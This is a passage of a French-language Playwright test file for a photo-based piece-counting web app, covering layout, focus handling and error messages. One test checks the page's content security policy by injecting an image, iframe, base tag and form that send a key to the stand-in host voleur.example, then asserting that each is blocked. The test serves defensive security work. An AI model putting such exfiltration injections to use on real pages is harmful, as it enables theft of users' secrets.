  await simuler(page, () => comptage([{ numero: 1, pieces: [{ id: 'clochette-brio', quantite: 1, confiance: 'faible' }, { id: 'courbe-petite', quantite: 1, confiance: 'faible' }], remarques: [] }]))
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect(page.getByRole('heading', { level: 1, name: 'Relire le comptage' })).toBeVisible()
  const droites = await page.locator('.piece').evaluateAll((l) => l.map((b) => b.getBoundingClientRect().right))
  expect(Math.max(...droites)).toBeLessThanOrEqual(390 - 16)
})

test('fermer une question rend le focus au bouton qui l’a ouverte', async ({ page }) => {
  await simuler(page, () => TROIS_ARBRES())
  await saisirCle(page)
  await choisirPhotos(page, 1)
  await page.getByRole('button', { name: 'Envoyer et compter' }).click()
  await page.getByRole('button', { name: 'Ne pas envoyer' }).click()
  await expect(page.getByRole('button', { name: 'Envoyer et compter' })).toBeFocused()
  await envoyer(page)
  await page.getByRole('button', { name: 'Remplacer la caisse…' }).click()
  await page.getByRole('button', { name: 'Non, garder la caisse' }).click()
  await expect(page.getByRole('button', { name: 'Remplacer la caisse…' })).toBeFocused()
})

for (const taille of [{ width: 640, height: 400 }, { width: 320, height: 568 }]) {
  test(`écran de ${taille.width}×${taille.height} : la question payante s’ouvre avec ses boutons au-dessus du menu`, async ({ page }) => {
    await page.setViewportSize(taille)
    await simuler(page, () => TROIS_ARBRES())
    await saisirCle(page)
    await choisirPhotos(page, 1)
    await page.getByRole('button', { name: 'Envoyer et compter' }).click()
    await expect(page.locator('.envoi')).toBeFocused()
    await expect.poll(() => sousLesYeux(page, '.envoi .bouton.principal')).toBe(true)
    expect(await sousLesYeux(page, '.envoi .bouton:not(.principal)')).toBe(true)
  })
}

test('chaque règle de contenu est en place : ni image, ni formulaire, ni greffon vers un tiers', async ({ page }) => {
  await arriver(page)
  const regles = (await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute('content')) ?? ''
  for (const regle of ["default-src 'self'", "img-src 'self' blob: data:", "object-src 'none'", "base-uri 'self'", "form-action 'none'", "worker-src 'self' blob:", "font-src 'self' data:"]) {
    expect(regles.split('; ')).toContain(regle)
  }
  const violee = (geste: string) =>
    page.evaluate(
      (geste) =>
        new Promise<string>((resolve) => {
          document.addEventListener('securitypolicyviolation', (e) => resolve(e.effectiveDirective), { once: true })
          if (geste === 'image') new Image().src = 'https://voleur.example/i.png?cle=x'
          if (geste === 'cadre') document.body.append(Object.assign(document.createElement('iframe'), { src: 'https://voleur.example/c?cle=x' }))
          if (geste === 'base') document.head.append(Object.assign(document.createElement('base'), { href: 'https://voleur.example/' }))
          if (geste === 'formulaire') {
            const f = Object.assign(document.createElement('form'), { action: 'https://voleur.example/f', method: 'post' })
            document.body.append(f)
            f.submit()
          }
        }),
      geste,
    )
  expect(await violee('image')).toBe('img-src')
  expect(await violee('cadre')).toBe('frame-src')
  expect(await violee('base')).toBe('base-uri')
  expect(await violee('formulaire')).toBe('form-action')
})

test('après une mise à jour qui a retiré le fichier d’analyse, on dit de recharger, pas qu’il n’y a plus de réseau', async ({ page }) => {
  const recues = await simuler(page, () => comptage([]))
  await saisirCle(page)
  await page.route('**/assets/analyse-*.js', (route) => route.fulfill({ status: 404 }))
  await choisirPhotos(page, 1)
  await envoyer(page)
  await expect(page.getByRole('alert')).toContainText('rechargez la page')
  expect(recues).toHaveLength(0)
})
